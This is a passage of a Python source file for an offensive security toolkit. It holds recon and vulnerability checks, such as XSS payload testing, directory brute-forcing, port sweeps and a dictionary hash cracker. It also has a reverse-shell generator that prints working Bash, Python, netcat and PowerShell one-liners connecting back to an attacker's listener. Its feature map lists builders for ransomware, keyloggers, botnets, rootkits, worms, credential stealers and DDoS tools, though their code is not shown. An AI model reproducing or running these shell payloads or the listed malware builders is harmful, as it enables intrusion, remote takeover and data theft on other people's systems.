    """22. XSS Vulnerability Scanner"""
    url = input(f"{Colors.CYAN}Enter URL with parameter: {Colors.END}")
    
    payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
        "javascript:alert('XSS')"
    ]
    
    print(f"\n{Colors.YELLOW}[*] Testing XSS payloads...{Colors.END}")
    
    for payload in payloads:
        encoded = urllib.parse.quote(payload)
        print(f"{Colors.CYAN}Testing: {payload[:30]}...{Colors.END}")
        
        try:
            test_url = url + encoded
            response = requests.get(test_url, timeout=5)
            if payload in response.text:
                print(f"{Colors.RED}[!] Possible XSS vulnerability detected!{Colors.END}")
            else:
                print(f"{Colors.GREEN}[+] Payload not reflected{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def directory_bruteforce():
    """23. Directory Bruteforce"""
    base_url = input(f"{Colors.CYAN}Enter base URL (e.g., http://example.com): {Colors.END}")
    
    common_dirs = ['admin', 'login', 'administrator', 'wp-admin', 'dashboard', 
                   'config', 'backup', 'test', 'dev', 'api', 'upload', 'uploads',
                   'images', 'css', 'js', 'includes', 'assets']
    
    print(f"\n{Colors.YELLOW}[*] Testing common directories...{Colors.END}")
    
    found = []
    for directory in common_dirs:
        url = f"{base_url}/{directory}"
        try:
            response = requests.get(url, timeout=3, allow_redirects=False)
            if response.status_code == 200:
                print(f"{Colors.GREEN}[+] Found: {url} (Status: {response.status_code}){Colors.END}")
                found.append(url)
            elif response.status_code == 403:
                print(f"{Colors.YELLOW}[!] Forbidden: {url} (Status: 403){Colors.END}")
        except:
            pass
    
    print(f"\n{Colors.CYAN}[*] Found {len(found)} accessible directories{Colors.END}")

def weak_password_checker():
    """24. Weak Password Checker"""
    password = input(f"{Colors.CYAN}Enter password to check: {Colors.END}")
    
    weak_passwords = ['password', '123456', 'qwerty', 'admin', 'letmein', 
                      'welcome', 'monkey', '12345678', 'abc123', 'password123']
    
    print(f"\n{Colors.YELLOW}[*] Checking password strength...{Colors.END}")
    
    if password.lower() in weak_passwords:
        print(f"{Colors.RED}[!] WARNING: This is a commonly used weak password!{Colors.END}")
    
    length = len(password)
    has_upper = any(c.isupper() for c in password)
    has_lower = any(c.islower() for c in password)
    has_digit = any(c.isdigit() for c in password)
    has_special = any(not c.isalnum() for c in password)
    
    score = sum([length >= 8, length >= 12, has_upper, has_lower, has_digit, has_special])
    
    print(f"\n{Colors.CYAN}Analysis:{Colors.END}")
    print(f"Length: {length} {'✓' if length >= 8 else '✗'}")
    print(f"Uppercase: {'✓' if has_upper else '✗'}")
    print(f"Lowercase: {'✓' if has_lower else '✗'}")
    print(f"Digits: {'✓' if has_digit else '✗'}")
    print(f"Special chars: {'✓' if has_special else '✗'}")
    
    if score >= 5:
        print(f"\n{Colors.GREEN}Strength: STRONG{Colors.END}")
    elif score >= 3:
        print(f"\n{Colors.YELLOW}Strength: MEDIUM{Colors.END}")
    else:
        print(f"\n{Colors.RED}Strength: WEAK{Colors.END}")

def ssl_vulnerability_check():
    """25. SSL/TLS Vulnerability Check"""
    domain = input(f"{Colors.CYAN}Enter domain: {Colors.END}")
    
    print(f"{Colors.YELLOW}[*] Opening SSL testing tools...{Colors.END}")
    webbrowser.open(f"https://www.ssllabs.com/ssltest/analyze.html?d={domain}")
    print(f"{Colors.GREEN}[+] SSL Labs will check for vulnerabilities like:{Colors.END}")
    print("  - Weak ciphers")
    print("  - Certificate issues")
    print("  - Protocol vulnerabilities")
    print("  - POODLE, BEAST, CRIME, etc.")

def open_port_vulnerabilities():
    """26. Open Port Vulnerabilities"""
    target = input(f"{Colors.CYAN}Enter target IP/domain: {Colors.END}")
    
    vulnerable_ports = {
        21: "FTP - Often allows anonymous access",
        23: "Telnet - Unencrypted, deprecated",
        25: "SMTP - Can be used for spam relay",
        3389: "RDP - Brute force target",
        445: "SMB - EternalBlue vulnerability",
        1433: "MSSQL - Database access",
        3306: "MySQL - Database access"
    }
    
    print(f"\n{Colors.YELLOW}[*] Scanning for potentially vulnerable ports...{Colors.END}")
    
    for port, description in vulnerable_ports.items():
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((target, port))
        if result == 0:
            print(f"{Colors.RED}[!] Port {port} OPEN - {description}{Colors.END}")
        sock.close()

def cms_detection():
    """27. CMS Detection"""
    url = input(f"{Colors.CYAN}Enter URL (include http/https): {Colors.END}")
    
    try:
        response = requests.get(url, timeout=5)
        content = response.text.lower()
        headers = response.headers
        
        print(f"\n{Colors.YELLOW}[*] Detecting CMS...{Colors.END}")
        
        cms_signatures = {
            'WordPress': ['wp-content', 'wp-includes', '/wp-json/'],
            'Joomla': ['joomla', '/components/', '/modules/'],
            'Drupal': ['drupal', '/sites/default/', 'Drupal.settings'],
            'Magento': ['magento', 'mage', '/skin/frontend/'],
            'Shopify': ['shopify', 'cdn.shopify.com'],
            'Wix': ['wix.com', 'parastorage.com']
        }
        
        detected = []
        for cms, signatures in cms_signatures.items():
            if any(sig in content for sig in signatures):
                detected.append(cms)
                print(f"{Colors.GREEN}[+] Detected: {cms}{Colors.END}")
        
        if not detected:
            print(f"{Colors.YELLOW}[-] No common CMS detected{Colors.END}")
        
        # Check generator meta tag
        if 'generator' in content:
            print(f"{Colors.CYAN}[*] Check source for generator meta tag{Colors.END}")
            
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def robots_txt_analyzer():
    """28. Robots.txt Analyzer"""
    domain = input(f"{Colors.CYAN}Enter domain (e.g., example.com): {Colors.END}")
    
    url = f"http://{domain}/robots.txt"
    
    try:
        response = requests.get(url, timeout=5)
        if response.status_code == 200:
            print(f"\n{Colors.GREEN}[+] robots.txt found:{Colors.END}\n")
            print(response.text)
            
            # Extract disallowed paths
            disallowed = [line.split(': ')[1] for line in response.text.split('\n') 
                         if line.startswith('Disallow:')]
            
            if disallowed:
                print(f"\n{Colors.YELLOW}[*] Interesting disallowed paths:{Colors.END}")
                for path in disallowed[:10]:
                    print(f"{Colors.CYAN}{path}{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[-] No robots.txt found{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def security_headers():
    """29. Security Headers Check"""
    url = input(f"{Colors.CYAN}Enter URL (include http/https): {Colors.END}")
    try:
        response = requests.get(url, timeout=5)
        headers = response.headers
        
        print(f"\n{Colors.YELLOW}[*] Security Headers Analysis:{Colors.END}")
        
        security_headers_check = {
            'Strict-Transport-Security': 'HSTS - Forces HTTPS',
            'Content-Security-Policy': 'CSP - Prevents XSS',
            'X-Frame-Options': 'Prevents clickjacking',
            'X-Content-Type-Options': 'Prevents MIME sniffing',
            'X-XSS-Protection': 'XSS filter',
            'Referrer-Policy': 'Controls referrer info',
            'Permissions-Policy': 'Feature policy'
        }
        
        for header, description in security_headers_check.items():
            if header in headers:
                print(f"{Colors.GREEN}[+] {header}: {headers[header]}{Colors.END}")
                print(f"    {description}")
            else:
                print(f"{Colors.RED}[-] {header}: MISSING{Colors.END}")
                print(f"    {description}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def clickjacking_test():
    """30. Clickjacking Test"""
    url = input(f"{Colors.CYAN}Enter URL (include http/https): {Colors.END}")
    
    try:
        response = requests.get(url, timeout=5)
        headers = response.headers
        
        print(f"\n{Colors.YELLOW}[*] Clickjacking Protection Test:{Colors.END}")
        
        if 'X-Frame-Options' in headers:
            value = headers['X-Frame-Options']
            print(f"{Colors.GREEN}[+] X-Frame-Options: {value}{Colors.END}")
            print(f"{Colors.GREEN}[+] Site is protected against clickjacking{Colors.END}")
        elif 'Content-Security-Policy' in headers and 'frame-ancestors' in headers['Content-Security-Policy']:
            print(f"{Colors.GREEN}[+] CSP frame-ancestors directive present{Colors.END}")
            print(f"{Colors.GREEN}[+] Site is protected against clickjacking{Colors.END}")
        else:
            print(f"{Colors.RED}[!] No clickjacking protection detected!{Colors.END}")
            print(f"{Colors.RED}[!] Site may be vulnerable to clickjacking attacks{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

# ==================== NETWORK TOOLS (31-40) ====================

def network_scanner():
    """31. Network Scanner"""
    network = input(f"{Colors.CYAN}Enter network (e.g., 192.168.1): {Colors.END}")
    
    print(f"\n{Colors.YELLOW}[*] Scanning network {network}.0/24...{Colors.END}")
    
    active_hosts = []
    for i in range(1, 255):
        ip = f"{network}.{i}"
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.1)
        result = sock.connect_ex((ip, 80))
        if result == 0:
            print(f"{Colors.GREEN}[+] Active: {ip}{Colors.END}")
            active_hosts.append(ip)
        sock.close()
    
    print(f"\n{Colors.CYAN}[*] Found {len(active_hosts)} active hosts{Colors.END}")

def arp_spoof_detector():
    """32. ARP Spoof Detector"""
    print(f"\n{Colors.YELLOW}[*] ARP Spoof Detection{Colors.END}")
    print(f"{Colors.CYAN}This feature requires root/admin privileges{Colors.END}")
    print(f"{Colors.CYAN}Install arpwatch or use: arp -a{Colors.END}")
    
    if platform.system() == "Windows":
        subprocess.run("arp -a", shell=True)
    else:
        subprocess.run("arp -n", shell=True)

def packet_sniffer():
    """33. Packet Sniffer"""
    print(f"\n{Colors.YELLOW}[*] Basic Packet Sniffer{Colors.END}")
    print(f"{Colors.RED}Requires admin/root privileges{Colors.END}")
    print(f"\n{Colors.CYAN}For full packet sniffing, use tools like:{Colors.END}")
    print("  - Wireshark")
    print("  - tcpdump")
    print("  - tshark")
    print("\n{Colors.YELLOW}Install scapy for Python-based sniffing: pip install scapy{Colors.END}")

def bandwidth_monitor():
    """34. Bandwidth Monitor"""
    print(f"\n{Colors.YELLOW}[*] Bandwidth Monitoring{Colors.END}")
    print(f"{Colors.CYAN}Recommended tools:{Colors.END}")
    print("  - iftop (Linux)")
    print("  - nethogs (Linux)")
    print("  - Windows Resource Monitor (Windows)")
    
    if platform.system() == "Windows":
        print(f"\n{Colors.GREEN}Opening Windows Resource Monitor...{Colors.END}")
        subprocess.run("perfmon /res", shell=True)

def mac_address_lookup():
    """35. MAC Address Lookup"""
    mac = input(f"{Colors.CYAN}Enter MAC address (e.g., 00:1A:2B:3C:4D:5E): {Colors.END}")
    
    # Extract OUI (first 6 characters)
    oui = mac.replace(':', '').replace('-', '')[:6].upper()
    
    print(f"\n{Colors.YELLOW}[*] Looking up vendor for OUI: {oui}{Colors.END}")
    webbrowser.open(f"https://www.macvendorlookup.com/search/{mac}")
    
    print(f"{Colors.GREEN}[+] Opened MAC vendor lookup tool{Colors.END}")

def ping_sweep():
    """36. Ping Sweep"""
    network = input(f"{Colors.CYAN}Enter network (e.g., 192.168.1): {Colors.END}")
    
    print(f"\n{Colors.YELLOW}[*] Performing ping sweep on {network}.0/24...{Colors.END}")
    
    active = []
    for i in range(1, 255):
        ip = f"{network}.{i}"
        param = "-n" if platform.system() == "Windows" else "-c"
        command = f"ping {param} 1 -w 1 {ip}"
        
        response = subprocess.run(command, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        
        if response.returncode == 0:
            print(f"{Colors.GREEN}[+] {ip} is UP{Colors.END}")
            active.append(ip)
    
    print(f"\n{Colors.CYAN}[*] Found {len(active)} active hosts{Colors.END}")

def dns_zone_transfer():
    """37. DNS Zone Transfer Test"""
    domain = input(f"{Colors.CYAN}Enter domain: {Colors.END}")
    
    print(f"\n{Colors.YELLOW}[*] Testing for DNS zone transfer vulnerability...{Colors.END}")
    
    try:
        import dns.resolver
        import dns.zone
        
        # Get nameservers
        ns_records = dns.resolver.resolve(domain, 'NS')
        
        for ns in ns_records:
            ns_name = str(ns.target).rstrip('.')
            print(f"\n{Colors.CYAN}[*] Testing nameserver: {ns_name}{Colors.END}")
            
            try:
                zone = dns.zone.from_xfr(dns.query.xfr(ns_name, domain))
                print(f"{Colors.RED}[!] VULNERABLE! Zone transfer successful!{Colors.END}")
                print(f"{Colors.YELLOW}Records found:{Colors.END}")
                for name in zone.nodes.keys():
                    print(f"  {name}")
            except:
                print(f"{Colors.GREEN}[+] Zone transfer denied (secure){Colors.END}")
    except ImportError:
        print(f"{Colors.YELLOW}Install dnspython: pip install dnspython{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def wifi_scanner():
    """38. WiFi Network Scanner"""
    print(f"\n{Colors.YELLOW}[*] WiFi Network Scanner{Colors.END}")
    
    if platform.system() == "Windows":
        print(f"{Colors.CYAN}Scanning available networks...{Colors.END}")
        subprocess.run("netsh wlan show networks", shell=True)
    elif platform.system() == "Linux":
        print(f"{Colors.CYAN}Use: sudo iwlist wlan0 scan{Colors.END}")
        print(f"{Colors.CYAN}Or: nmcli dev wifi{Colors.END}")
    elif platform.system() == "Darwin":  # macOS
        subprocess.run("/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport -s", shell=True)

def tcp_udp_test():
    """39. TCP/UDP Connection Test"""
    target = input(f"{Colors.CYAN}Enter target IP: {Colors.END}")
    port = int(input(f"{Colors.CYAN}Enter port: {Colors.END}"))
    protocol = input(f"{Colors.CYAN}Protocol [TCP/UDP]: {Colors.END}").upper()
    
    if protocol == "TCP":
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        result = sock.connect_ex((target, port))
        
        if result == 0:
            print(f"{Colors.GREEN}[+] TCP Port {port} is OPEN{Colors.END}")
        else:
            print(f"{Colors.RED}[-] TCP Port {port} is CLOSED{Colors.END}")
        sock.close()
    
    elif protocol == "UDP":
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(3)
        
        try:
            sock.sendto(b"test", (target, port))
            data, addr = sock.recvfrom(1024)
            print(f"{Colors.GREEN}[+] UDP Port {port} responded{Colors.END}")
        except socket.timeout:
            print(f"{Colors.YELLOW}[-] UDP Port {port} - No response (may be open or filtered){Colors.END}")
        sock.close()

def network_interface_info():
    """40. Network Interface Info"""
    print(f"\n{Colors.GREEN}[+] Network Interface Information:{Colors.END}")
    
    if platform.system() == "Windows":
        subprocess.run("ipconfig /all", shell=True)
    else:
        subprocess.run("ifconfig", shell=True)

# ==================== CRYPTOGRAPHY (41-45) ====================

def hash_generator():
    """41. Hash Generator"""
    text = input(f"{Colors.CYAN}Enter text to hash: {Colors.END}")
    
    print(f"\n{Colors.GREEN}[+] Hashes:{Colors.END}")
    print(f"{Colors.CYAN}MD5:    {Colors.END}{hashlib.md5(text.encode()).hexdigest()}")
    print(f"{Colors.CYAN}SHA1:   {Colors.END}{hashlib.sha1(text.encode()).hexdigest()}")
    print(f"{Colors.CYAN}SHA256: {Colors.END}{hashlib.sha256(text.encode()).hexdigest()}")
    print(f"{Colors.CYAN}SHA512: {Colors.END}{hashlib.sha512(text.encode()).hexdigest()}")

def hash_cracker():
    """42. Hash Cracker (Dictionary)"""
    hash_value = input(f"{Colors.CYAN}Enter hash to crack: {Colors.END}").lower()
    hash_type = input(f"{Colors.CYAN}Hash type [md5/sha1/sha256]: {Colors.END}").lower()
    
    # Common passwords to try
    wordlist = ['password', '123456', 'admin', 'letmein', 'welcome', 'monkey',
                '12345678', 'qwerty', 'abc123', 'password123', '111111', 
                'iloveyou', 'dragon', 'master', 'sunshine']
    
    print(f"\n{Colors.YELLOW}[*] Attempting to crack hash using dictionary...{Colors.END}")
    
    found = False
    for word in wordlist:
        if hash_type == 'md5':
            test_hash = hashlib.md5(word.encode()).hexdigest()
        elif hash_type == 'sha1':
            test_hash = hashlib.sha1(word.encode()).hexdigest()
        elif hash_type == 'sha256':
            test_hash = hashlib.sha256(word.encode()).hexdigest()
        else:
            print(f"{Colors.RED}[-] Unsupported hash type{Colors.END}")
            return
        
        if test_hash == hash_value:
            print(f"{Colors.GREEN}[+] CRACKED! Password is: {word}{Colors.END}")
            found = True
            break
    
    if not found:
        print(f"{Colors.RED}[-] Password not found in dictionary{Colors.END}")
        print(f"{Colors.YELLOW}[*] Try a larger wordlist or use tools like hashcat/john{Colors.END}")

def base64_tool():
    """43. Base64 Encoder/Decoder"""
    choice = input(f"{Colors.CYAN}[E]ncode or [D]ecode? {Colors.END}").upper()
    text = input(f"{Colors.CYAN}Enter text: {Colors.END}")
    
    if choice == 'E':
        encoded = base64.b64encode(text.encode()).decode()
        print(f"{Colors.GREEN}Encoded: {encoded}{Colors.END}")
    elif choice == 'D':
        try:
            decoded = base64.b64decode(text).decode()
            print(f"{Colors.GREEN}Decoded: {decoded}{Colors.END}")
        except:
            print(f"{Colors.RED}[-] Invalid Base64 string{Colors.END}")

def caesar_cipher():
    """44. Caesar Cipher"""
    choice = input(f"{Colors.CYAN}[E]ncrypt or [D]ecrypt? {Colors.END}").upper()
    text = input(f"{Colors.CYAN}Enter text: {Colors.END}")
    shift = int(input(f"{Colors.CYAN}Enter shift value (1-25): {Colors.END}"))
    
    if choice == 'D':
        shift = -shift
    
    result = ""
    for char in text:
        if char.isalpha():
            ascii_offset = 65 if char.isupper() else 97
            result += chr((ord(char) - ascii_offset + shift) % 26 + ascii_offset)
        else:
            result += char
    
    print(f"{Colors.GREEN}Result: {result}{Colors.END}")

def password_strength():
    """45. Password Strength Analyzer"""
    password = input(f"{Colors.CYAN}Enter password to analyze: {Colors.END}")
    
    length = len(password)
    has_upper = any(c.isupper() for c in password)
    has_lower = any(c.islower() for c in password)
    has_digit = any(c.isdigit() for c in password)
    has_special = any(not c.isalnum() for c in password)
    
    # Check for common patterns
    common_patterns = ['123', 'abc', 'qwerty', 'password', 'admin']
    has_pattern = any(pattern in password.lower() for pattern in common_patterns)
    
    score = sum([length >= 8, length >= 12, length >= 16, has_upper, has_lower, 
                 has_digit, has_special, not has_pattern])
    
    print(f"\n{Colors.YELLOW}[*] Password Strength Analysis:{Colors.END}")
    print(f"Length: {length} {'✓' if length >= 8 else '✗'}")
    print(f"Uppercase: {'✓' if has_upper else '✗'}")
    print(f"Lowercase: {'✓' if has_lower else '✗'}")
    print(f"Digits: {'✓' if has_digit else '✗'}")
    print(f"Special chars: {'✓' if has_special else '✗'}")
    print(f"No common patterns: {'✓' if not has_pattern else '✗'}")
    
    # Entropy calculation
    char_space = 0
    if has_lower: char_space += 26
    if has_upper: char_space += 26
    if has_digit: char_space += 10
    if has_special: char_space += 32
    
    import math
    entropy = length * math.log2(char_space) if char_space > 0 else 0
    
    print(f"\nEntropy: {entropy:.2f} bits")
    
    if score >= 7:
        print(f"\n{Colors.GREEN}Strength: VERY STRONG{Colors.END}")
    elif score >= 5:
        print(f"\n{Colors.GREEN}Strength: STRONG{Colors.END}")
    elif score >= 3:
        print(f"\n{Colors.YELLOW}Strength: MEDIUM{Colors.END}")
    else:
        print(f"\n{Colors.RED}Strength: WEAK{Colors.END}")

# ==================== UTILITIES (46-50) ====================

def generate_reverse_shell():
    """46. Generate Reverse Shell"""
    print(f"\n{Colors.RED}WARNING: Only use on systems you own or have permission to test!{Colors.END}")
    
    ip = input(f"{Colors.CYAN}Enter your IP (listener): {Colors.END}")
    port = input(f"{Colors.CYAN}Enter port: {Colors.END}")
    
    shells = {
        "Bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
        "Python": f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
        "Netcat": f"nc -e /bin/sh {ip} {port}",
        "PowerShell": f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"{ip}\",{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"
    }
    
    print(f"\n{Colors.GREEN}[+] Reverse Shell Payloads:{Colors.END}\n")
    for name, payload in shells.items():
        print(f"{Colors.CYAN}{name}:{Colors.END}")
        print(f"{payload}\n")

def generate_wordlist():
    """47. Generate Wordlist"""
    base_word = input(f"{Colors.CYAN}Enter base word: {Colors.END}")
    
    print(f"\n{Colors.YELLOW}[*] Generating variations...{Colors.END}\n")
    
    wordlist = set()
    
    # Add base word
    wordlist.add(base_word)
    wordlist.add(base_word.lower())
    wordlist.add(base_word.upper())
    wordlist.add(base_word.capitalize())
    
    # Add with numbers
    for i in range(100):
        wordlist.add(f"{base_word}{i}")
        wordlist.add(f"{i}{base_word}")
    
    # Add with special chars
    special = ['!', '@', '#', '$', '123', '2023', '2024']
    for s in special:
        wordlist.add(f"{base_word}{s}")
    
    # Common substitutions (leet speak)
    leet = {'a': '4', 'e': '3', 'i': '1', 'o': '0', 's': '5', 't': '7'}
    leet_word = base_word.lower()
    for old, new in leet.items():
        leet_word = leet_word.replace(old, new)
    wordlist.add(leet_word)
    
    print(f"{Colors.GREEN}[+] Generated {len(wordlist)} variations{Colors.END}")
    
    save = input(f"\n{Colors.CYAN}Save to file? [y/n]: {Colors.END}").lower()
    if save == 'y':
        filename = f"wordlist_{base_word}.txt"
        with open(filename, 'w') as f:
            for word in sorted(wordlist):
                f.write(word + '\n')
        print(f"{Colors.GREEN}[+] Saved to {filename}{Colors.END}")
    else:
        for word in list(wordlist)[:20]:
            print(f"  {word}")
        print(f"\n{Colors.YELLOW}... and {len(wordlist) - 20} more{Colors.END}")

def log_analyzer():
    """48. Log Analyzer"""
    filepath = input(f"{Colors.CYAN}Enter log file path: {Colors.END}")
    
    if not os.path.exists(filepath):
        print(f"{Colors.RED}[-] File not found{Colors.END}")
        return
    
    print(f"\n{Colors.YELLOW}[*] Analyzing log file...{Colors.END}\n")
    
    try:
        with open(filepath, 'r', errors='ignore') as f:
            lines = f.readlines()
        
        print(f"{Colors.GREEN}[+] Total lines: {len(lines)}{Colors.END}")
        
        # Count error keywords
        errors = sum(1 for line in lines if any(keyword in line.lower() for keyword in ['error', 'fail', 'exception', 'critical']))
        warnings = sum(1 for line in lines if 'warning' in line.lower())
        
        print(f"{Colors.RED}[+] Errors: {errors}{Colors.END}")
        print(f"{Colors.YELLOW}[+] Warnings: {warnings}{Colors.END}")
        
        # Extract IPs
        ip_pattern = r'\b(?:\d{1,3}\.){3}\d{1,3}\b'
        ips = []
        for line in lines:
            ips.extend(re.findall(ip_pattern, line))
        
        if ips:
            ip_counts = Counter(ips)
            print(f"\n{Colors.CYAN}[+] Top IPs:{Colors.END}")
            for ip, count in ip_counts.most_common(5):
                print(f"  {ip}: {count} occurrences")
        
        # Show recent errors
        print(f"\n{Colors.CYAN}[+] Recent errors (last 5):{Colors.END}")
        error_lines = [line for line in lines if any(keyword in line.lower() for keyword in ['error', 'fail', 'exception'])]
        for line in error_lines[-5:]:
            print(f"  {line.strip()[:100]}")
    
    except Exception as e:
        print(f"{Colors.RED}[-] Error: {e}{Colors.END}")

def qr_code_generator():
    """49. QR Code Generator"""
    text = input(f"{Colors.CYAN}Enter text for QR code: {Colors.END}")
    
    try:
        import qrcode
        
        qr = qrcode.QRCode(version=1, box_size=10, border=5)
        qr.add_data(text)
        qr.make(fit=True)
        
        img = qr.make_image(fill_color="black", back_color="white")
        filename = "qrcode.png"
        img.save(filename)
        
        print(f"{Colors.GREEN}[+] QR code saved to {filename}{Colors.END}")
    except ImportError:
        print(f"{Colors.YELLOW}[*] qrcode library not installed{Colors.END}")
        print(f"{Colors.YELLOW}[*] Opening online QR generator...{Colors.END}")
        webbrowser.open(f"https://www.qr-code-generator.com/")

def system_info():
    """50. System Information"""
    print(f"\n{Colors.GREEN}[+] System Information:{Colors.END}\n")
    print(f"{Colors.CYAN}OS:{Colors.END} {platform.system()} {platform.release()}")
    print(f"{Colors.CYAN}Architecture:{Colors.END} {platform.machine()}")
    print(f"{Colors.CYAN}Processor:{Colors.END} {platform.processor()}")
    print(f"{Colors.CYAN}Hostname:{Colors.END} {socket.gethostname()}")
    print(f"{Colors.CYAN}Python Version:{Colors.END} {sys.version}")
    
    # Get local IP
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
        print(f"{Colors.CYAN}Local IP:{Colors.END} {local_ip}")
    except:
        pass
    
    # CPU info
    try:
        import psutil
        print(f"{Colors.CYAN}CPU Cores:{Colors.END} {psutil.cpu_count()}")
        print(f"{Colors.CYAN}RAM:{Colors.END} {psutil.virtual_memory().total / (1024**3):.2f} GB")
    except ImportError:
        print(f"{Colors.YELLOW}[*] Install psutil for more info: pip install psutil{Colors.END}")

# ==================== MAIN MENU ====================



# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE MAP  (all 104 tools)
# ══════════════════════════════════════════════════════════════════════════════

ALL_FEATURES = {
    '1':  dns_lookup,            '2':  reverse_dns,           '3':  whois_lookup,
    '4':  port_scanner,          '5':  subdomain_enum,        '6':  email_harvester,
    '7':  ip_geolocation,        '8':  http_headers,          '9':  ssl_certificate_info,
    '10': traceroute_tool,
    '11': username_search,       '12': email_breach_check,    '13': phone_number_lookup,
    '14': social_media_finder,   '15': domain_registration_info, '16': ip_address_info,
    '17': metadata_extractor,    '18': google_dork_generator, '19': paste_site_search,
    '20': github_user_intel,
    '21': sql_injection_tester,  '22': xss_scanner,           '23': directory_bruteforce,
    '24': weak_password_checker, '25': ssl_vulnerability_check,'26': open_port_vulnerabilities,
    '27': cms_detection,         '28': robots_txt_analyzer,   '29': security_headers,
    '30': clickjacking_test,
    '31': network_scanner,       '32': arp_spoof_detector,    '33': packet_sniffer,
    '34': bandwidth_monitor,     '35': mac_address_lookup,    '36': ping_sweep,
    '37': dns_zone_transfer,     '38': wifi_scanner,          '39': tcp_udp_test,
    '40': network_interface_info,
    '41': hash_generator,        '42': hash_cracker,          '43': base64_tool,
    '44': caesar_cipher,         '45': password_strength,
    '46': generate_reverse_shell,'47': generate_wordlist,     '48': log_analyzer,
    '49': qr_code_generator,     '50': system_info,
    '73': api_endpoint_fuzzer,   '74': api_auth_tester,       '75': graphql_introspect,
    '76': rate_limit_tester,     '77': mass_assignment_tester,'78': idor_tester,
    '79': api_key_leak_scanner,  '80': open_redirect_tester,
    '81': smb_enum,              '82': ldap_anon_test,        '83': kerberoast_hints,
    '84': rpc_mapper,            '85': snmp_tester,           '86': responder_guide,
    '87': ad_spray,
    '88': linux_privesc_check,   '89': windows_privesc_check, '90': credential_hunter,
    '91': pivot_mapper,          '92': process_auditor,       '93': sensitive_data_scanner,
    '94': cert_transparency_monitor,'95': email_pattern_guesser,'96': ssti_tester,
    '97': xxe_generator,         '98': http_smuggling_probe,  '99': cve_lookup,
    '100': cvss_calculator,
    '101': multi_layer_encoder,  '102': url_encoder,          '103': shell_obfuscator,
    '104': targeted_wordlist,
    '105': ransomware_builder,
    '106': keylogger_builder,
    '107': botnet_builder,
    '108': crypto_mining_malware,
    '109': credential_stealer,
    '110': network_spreader,
    '111': rootkit_builder,
    '112': worm_generator,
    '113': ddos_toolkit,
    '114': exploit_kit_builder,
    '115': backdoor_factory,
    '116': spyware_suite,
    '117': social_engineering_toolkit,
    '118': wireless_attacks,
    '119': mobile_malware,
    '120': zero_day_exploit_generator,
    '121': apt_simulator,
    '122': fileless_malware_builder,
    '123': browser_exploitation_framework,
    '124': iot_malware_generator,
    '125': supply_chain_attack_toolkit,
    '126': advanced_keylogger_framework,
    '127': polymorphic_malware_generator,
    '128': c2_server_builder,
    '129': anti_forensic_toolkit,
    '130': zero_knowledge_exploit_db,
    '131': advanced_phishing_framework,
    '132': cryptocurrency_theft_toolkit,
    '133': ics_malware_generator,
    '134': cloud_exploitation_framework,
    '135': ai_powered_attack_generator,
}

TOOL_META.update({
    '1':('RECON','DNS Lookup'),'2':('RECON','Reverse DNS Lookup'),'3':('RECON','WHOIS Lookup'),
    '4':('RECON','Port Scanner'),'5':('RECON','Subdomain Enumeration'),'6':('RECON','Email Harvester'),
    '7':('RECON','IP Geolocation'),'8':('RECON','HTTP Headers Analysis'),
    '9':('RECON','SSL/TLS Certificate Info'),'10':('RECON','Traceroute'),
    '11':('OSINT','Username Search'),'12':('OSINT','Email Breach Check'),
    '13':('OSINT','Phone Number Lookup'),'14':('OSINT','Social Media Finder'),
    '15':('OSINT','Domain Registration Info'),'16':('OSINT','IP Address Info'),
    '17':('OSINT','Metadata Extractor'),'18':('OSINT','Google Dork Generator'),
    '19':('OSINT','Paste Site Search'),'20':('OSINT','GitHub User Intel'),
    '21':('VULN','SQL Injection Tester'),'22':('VULN','XSS Scanner'),
    '23':('VULN','Directory Bruteforce'),'24':('VULN','Weak Password Checker'),
    '25':('VULN','SSL/TLS Vuln Check'),'26':('VULN','Open Port Vulnerabilities'),
    '27':('VULN','CMS Detection'),'28':('VULN','Robots.txt Analyzer'),
    '29':('VULN','Security Headers Check'),'30':('VULN','Clickjacking Test'),
    '31':('NET','Network Scanner'),'32':('NET','ARP Spoof Detector'),
    '33':('NET','Packet Sniffer'),'34':('NET','Bandwidth Monitor'),
    '35':('NET','MAC Address Lookup'),'36':('NET','Ping Sweep'),
    '37':('NET','DNS Zone Transfer'),'38':('NET','WiFi Scanner'),
    '39':('NET','TCP/UDP Connection Test'),'40':('NET','Network Interface Info'),
    '41':('CRYPTO','Hash Generator'),'42':('CRYPTO','Hash Cracker'),
